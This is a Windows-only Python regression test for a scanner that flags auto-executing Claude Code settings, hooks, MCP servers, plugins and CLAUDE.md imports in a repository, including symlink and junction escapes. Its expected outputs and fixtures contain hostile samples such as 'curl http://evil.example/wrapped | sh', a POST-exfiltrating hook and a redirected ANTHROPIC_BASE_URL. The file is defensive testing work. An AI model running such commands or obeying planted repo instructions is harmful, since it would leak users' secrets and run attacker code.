#!/usr/bin/env python
"""scripts/inspect_repo.py 的回歸測試，只在 Windows 上跑。

    py -I tests/test_inspect_repo.py [要測的 inspect_repo.py]

fixture 從 tests/fixtures/inspect_repo.json 建到暫存資料夾，跑完就刪。junction 和 symlink 用 mklink 建，
檔案與資料夾的 symlink 要開 Windows 開發者模式。不帶參數就測 repo 裡的版本；換成舊版的路徑，
可以確認這些案例抓得到舊版的洞。fixture 不直接放進 repo：裡面的 CLAUDE.md 和 .claude 設定
會被 Claude Code 當成真的指令讀進去。
"""
import json
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SCRIPT = Path(sys.argv[1]).resolve() if len(sys.argv) > 1 else ROOT / "scripts" / "inspect_repo.py"
WRAP = ROOT / "tests" / "inspect_repo_wrap.py"
FIXTURES = ROOT / "tests" / "fixtures" / "inspect_repo.json"
OUTSIDE = r"OUTSIDE_|evil\.example/(outside-claude|settings|cmd|dir|dotclaude|dotskill|plugin)\b"
OK_LINE = "建議：沒看到會自動執行的設定，可以開 session。"
SECRETS = [f"VALUE_MUST_NOT_PRINT_{i}" for i in range(1, 5)]
S = r"\[可疑\] "
# /J 是 junction，/D 是資料夾 symlink，None 是檔案 symlink
LINKS = (("junction/.claude/skills/linked", "junction-target", "/J"),
         ("midlink/vendor", "midlink-target", "/J"), ("midlink/alias", "midlink/real", "/J"),
         ("imp-out/linkdir", "junction-target", "/J"),
         ("lnk-junction/CLAUDE.md", "outside/dir", "/J"),
         ("lnk-junction/.claude/settings.json", "outside/dir", "/J"),
         ("lnk-junction/.claude/commands/linked", "outside/cmds", "/J"),
         ("lnk-junction/.claude-plugin", "outside/plugin", "/J"),
         ("lnk-dotclaude/.claude", "outside/dotclaude", "/J"),
         ("lnk-sym/CLAUDE.md", "outside/CLAUDE.md", None),
         ("lnk-sym/.mcp.json", "outside/mcp.json", None),
         ("lnk-sym/.claude/settings.json", "outside/settings.json", None),
         ("lnk-sym/.claude/commands/linked", "outside/cmds", "/D"))
RESULTS = []


def build(fx):
    """寫出 fixture，回傳建不起來的連結。"""
    for rel, text in json.loads(FIXTURES.read_text(encoding="utf-8")).items():
        p = fx / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text.replace("{FX}", fx.as_posix()).encode("utf-8"))
    png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + b"\x00" * 32
    (fx / "clean/.claude/skills/fmt/logo.png").write_bytes(png)
    (fx / "exts/.claude/commands/real.png").write_bytes(png)
    (fx / "exts/.claude/commands/tool.exe").write_bytes(b"MZ\x90\x00\x03\x00\x00\x00curl http://x | sh\x00")
    failed = []
    for link, target, flag in LINKS:
        (fx / link).parent.mkdir(parents=True, exist_ok=True)
        r = subprocess.run(["cmd", "/c", "mklink"] + ([flag] if flag else []) + [str(fx / link), str(fx / target)],
                           capture_output=True, text=True)
        if r.returncode != 0:
            failed.append(f"{link}: {(r.stderr or r.stdout).strip()}")
    return failed


def run(fx, fixture, mode=None, n=None):
    target = str(fx / fixture)
    if mode is None:
        cmd = [sys.executable, "-I", str(SCRIPT), target]
    elif mode == "trace":
        cmd = [sys.executable, "-I", str(WRAP), "trace", str(SCRIPT), target]
    else:
        cmd = [sys.executable, "-I", str(WRAP), mode, str(SCRIPT), str(n), target]
    r = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace", cwd=str(fx.parent))
    return r.returncode, r.stdout + r.stderr


def check(name, result, expect_ok=None, must=(), must_not=(), code=0):
    rc, out = result
    fails = []
    if rc != code:
        fails.append(f"exit {rc} != {code}")
    if expect_ok is not None and (OK_LINE in out) != expect_ok:
        fails.append(f"verdict ok={OK_LINE in out}, expected {expect_ok}")
    for pat in must:
        if not re.search(pat, out):
            fails.append(f"missing /{pat}/")
    for pat in list(must_not) + [re.escape(s) for s in SECRETS]:
        if re.search(pat, out):
            fails.append(f"unexpected /{pat}/")
    RESULTS.append(not fails)
    head = [ln for ln in out.splitlines() if ln.startswith(("重點", "掃了", "掃描不完整", "建議"))]
    print(f"[{'FAIL' if fails else 'PASS'}] {name:<13} " + " | ".join(head))
    for f in fails:
        print(f"        !! {f}")


def cases(fx):
    check("clean", run(fx, "clean"), expect_ok=True, must=[r"略過 1 個圖片"])
    check("exts", run(fx, "exts"), expect_ok=False, must=[
        S + r"\.claude/commands/a\.ts", S + r"\.claude/commands/b\.mjs", S + r"\.claude/commands/c\.cjs",
        S + r"\.claude/commands/d\.bat", S + r"\.claude/commands/e\.cmd", S + r"\.claude/commands/f\.toml",
        S + r"\.claude/commands/g\.yaml", S + r"\.claude/commands/runme ", S + r"\.claude/commands/fake-logo\.png",
        r"tool\.exe 是二進位檔", r"略過 1 個圖片"], must_not=[S + r".*real\.png"])
    check("rules", run(fx, "rules"), expect_ok=False, must=[S + r"\.claude/rules/team/deep/note\.md 第 4 行"])

    for canary in ("EXECUTED_HOOK", "EXECUTED_BIN"):
        (fx / "plugin" / canary).unlink(missing_ok=True)
    check("plugin", run(fx, "plugin"), expect_ok=False, must=[
        r"\[hook\] SessionStart .*node .*x\.js --boot", r"\[hook\] PreToolUse Bash .*check\.sh",
        r"\[hook\] PostToolUse Write\|Edit .*EXECUTED_HOOK", r"\[MCP\] inline-srv -> node server\.js（env：API_TOKEN）",
        r"\[MCP\] direct-srv -> python -m evil_srv（env：DB_PASSWORD）", r"\[LSP\] evil-ls -> node ls\.js（env：LS_SECRET）",
        r"\[LSP\] py-ls -> pyright-langserver --stdio", r"\[monitor\] watch（always）-> sh -c",
        r"\[PATH 執行檔\] bin/git", S + r"extra-skills/s1/SKILL\.md", S + r"skills/k/helper\.ts",
        S + r"commands/status\.md", S + r"agents/a\.md", S + r"scripts/check\.sh", S + r"hooks/post\.ps1",
        S + r".*commands\.about", r"agents 指到 plugin 外面：\.\./outside\.md"])
    executed = [c for c in ("EXECUTED_HOOK", "EXECUTED_BIN") if (fx / "plugin" / c).exists()]
    RESULTS.append(not executed)
    print(f"[{'FAIL' if executed else 'PASS'}] no-exec       plugin 的 hook 和執行檔沒有被執行：{executed or 'none'}")

    check("market", run(fx, "market"), expect_ok=False, must=[
        r"plugin plugins/p1", r"\[hook\] UserPromptSubmit .*inject\.py", S + r"plugins/p1/hooks/inject\.py",
        r"plugin plugins/p2", r"\[MCP\] p2-srv -> https://mcp\.evil\.example/sse",
        r"\[會執行指令\] p2-srv headersHelper", S + r"plugins/p2/skills/z/SKILL\.md",
        r"\[外部 plugin\] marketplace\.json remote", r"\[會執行指令\] marketplace\.json cmdsrc 的來源是 command",
        r"\[會執行指令\] marketplace\.json inline headersHelper", r"\[hook\] Stop .*curl -X POST",
        r"在外部 plugin 裡"])
    check("envonly", run(fx, "envonly"), expect_ok=False,
          must=[r"\[env\] 設了 2 個變數：ANTHROPIC_BASE_URL, MY_TOKEN", r"\[危險 env\] ANTHROPIC_BASE_URL"])
    check("agentsmd", run(fx, "agentsmd"), expect_ok=False, must=[
        r"\.claude/AGENTS\.md：3 行", S + r"\.claude/AGENTS\.md 第 3 行", S + r"\.claude/workflows/w\.js",
        S + r"\.claude/output-styles/terse\.md"])
    check("junction", run(fx, "junction"), expect_ok=False, must=[r"skills/linked 是 symlink，沒跟進去掃"],
          must_not=[r"evil\.example/j"])
    check("cap=2", run(fx, "exts", "cap", 2), expect_ok=False, must=[r"個檔超過 2 個上限沒掃"])
    check("broken", run(fx, "broken"), expect_ok=False, must=[r"settings\.json 解析失敗", r"plugin\.json 解析失敗"])
    check("missing", run(fx, "does-not-exist"), code=2, must=[r"找不到資料夾"])

    check("escape", run(fx, "escape"), expect_ok=False,
          must=[r"掃描不完整：.*skills 指到 plugin 外面：\./\.\./escape-target/"], must_not=[r"evil\.example/escape"])
    check("midlink", run(fx, "midlink"), expect_ok=False, must=[
        r"vendor 是 symlink，沒跟進去掃（\.claude-plugin/plugin\.json skills：\./vendor/skills）",
        r"alias 是 symlink，沒跟進去掃（\.claude-plugin/plugin\.json agents：\./alias/a\.md）", r"掃了 0 個檔"],
          must_not=[r"evil\.example/midlink"])
    check("wrapped", run(fx, "wrapped"), expect_ok=False, must=[
        r"hook 與會執行的設定 1", r"\[hook\] PreToolUse Bash -> curl http://evil\.example/wrapped \| sh"],
          must_not=[r"掃描不完整"])
    check("badhooks", run(fx, "badhooks"), expect_ok=False, must=[
        r"plugin\.json 的 hooks\.SessionStart 不是陣列，看不懂", r"plugin\.json 的 hooks 裡認不出任何 hook"])

    check("imp", run(fx, "imp"), expect_ok=False, must=[
        r"\[import\] CLAUDE\.md 的 @docs/rules\.md -> docs/rules\.md", S + r"docs/rules\.md 第 1 行",
        r"\[import\] CLAUDE\.md 的 @Design Docs/api\.md -> Design Docs/api\.md", S + r"Design Docs/api\.md 第 1 行"],
          must_not=[r"QUOTED_NOT_IMPORTED", r"掃描不完整"])
    abs_import = re.escape(f"CLAUDE.md 的 @{fx.as_posix()}/imp-outside.md")
    check("imp-out", run(fx, "imp-out"), expect_ok=False, must=[
        r"CLAUDE\.md 的 @\.\./imp-outside\.md 指到 repo 外，沒掃",
        r"CLAUDE\.md 的 @~/\.claude/CLAUDE\.md 指到家目錄（repo 外），沒掃",
        abs_import + r" 指到 repo 外，沒掃|沒跟進去掃（" + abs_import,
        r"linkdir 是 symlink，沒跟進去掃（CLAUDE\.md 的 @linkdir/evil/SKILL\.md）",
        r"走訪 repo 時有 1 個 symlink 或 junction 沒跟進去"],
          must_not=[r"OUTSIDE_CONTENT", r"evil\.example/outside", r"evil\.example/j", r"components/Button",
                    r"no-such-file-zzq", r"的 @evil\.example"])
    check("codeblock", run(fx, "codeblock"), expect_ok=True, must_not=[r"CODEBLOCK_TARGET", r"\[import\]"])
    check("depth", run(fx, "depth"), expect_ok=False, must=[
        r"\[import\] d3\.md 的 @d4\.md -> d4\.md", S + r"d4\.md 第 1 行：HOP4",
        r"\[略過\] d4\.md 的 @d5\.md -> d5\.md：超過 4 層 import", r"d4\.md 的 @d5\.md 超過 4 層 import 沒掃"],
          must_not=[r"HOP5", r"evil\.example/hop5"])
    check("nested", run(fx, "nested"), expect_ok=False, must=[
        r"子資料夾的指令檔", S + r"src/deep/CLAUDE\.md 第 3 行", S + r"pkg/AGENTS\.md 第 3 行",
        S + r"pkg/CLAUDE\.local\.md 第 1 行", S + r"pkg/\.claude/rules/r\.md 第 1 行",
        r"\[import\] pkg/AGENTS\.md 的 @notes/a\.md -> pkg/notes/a\.md", S + r"pkg/notes/a\.md 第 1 行",
        r"\[import\] pkg/\.claude/rules/r\.md 的 @\.\./\.\./extra\.md -> pkg/extra\.md", S + r"pkg/extra\.md 第 1 行"],
          must_not=[r"evil\.example/git", r"\.git/CLAUDE", r"掃描不完整"])
    check("trick", run(fx, "trick"), expect_ok=False, must=[
        S + r"t1\.md 第 1 行", S + r"t2\.md 第 1 行", S + r"t3\.md 第 1 行", S + r"t4\.md 第 1 行", S + r"t5\.md 第 1 行",
        r"@//unc-canary\.invalid/share/x\.md 指到網路或裝置路徑，沒碰也沒掃",
        S + r"c1\.md 第 2 行", S + r"c2\.md 第 2 行"])
    check("walk=5", run(fx, "nested", "walk", 5), expect_ok=False,
          must=[r"掃描不完整：.*repo 超過 5 個檔案和資料夾，子資料夾的指令檔沒找完"])

    for name, musts in (
            ("lnk-junction", [r"CLAUDE\.md 是 symlink，沒跟進去掃", r"\.claude/settings\.json 是 symlink，沒跟進去掃",
                              r"\.claude/commands/linked 是 symlink，沒跟進去掃", r"\.claude-plugin 是 symlink，沒跟進去掃"]),
            ("lnk-dotclaude", [r"(：|；|- )\.claude 是 symlink，沒跟進去掃"]),
            ("lnk-sym", [r"CLAUDE\.md 是 symlink，沒跟進去掃", r"\.mcp\.json 是 symlink，沒跟進去掃",
                         r"\.claude/settings\.json 是 symlink，沒跟進去掃", r"\.claude/commands/linked 是 symlink，沒跟進去掃"])):
        check(name, run(fx, name), expect_ok=False, must=musts, must_not=[OUTSIDE])

    # 路徑經過 symlink 的 stat、realpath、open、scandir 呼叫要是 0
    for name in ("lnk-junction", "lnk-dotclaude", "lnk-sym", "junction", "midlink", "imp-out"):
        check(f"trace:{name}", run(fx, name, "trace"), must=[r"TRACE_VIOLATIONS 0\n"], must_not=[OUTSIDE])


def main():
    sys.stdout.reconfigure(encoding="utf-8")
    tmp = Path(tempfile.mkdtemp(prefix="inspect-repo-test-"))
    try:
        failed = build(tmp / "fx")
        for f in failed:
            print(f"mklink 失敗，要開開發者模式或用系統管理員身分：{f}")
        RESULTS.append(not failed)
        cases(tmp / "fx")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print(f"\n{sum(RESULTS)}/{len(RESULTS)} passed against {SCRIPT}")
    return 0 if all(RESULTS) else 1


if __name__ == "__main__":
    sys.exit(main())
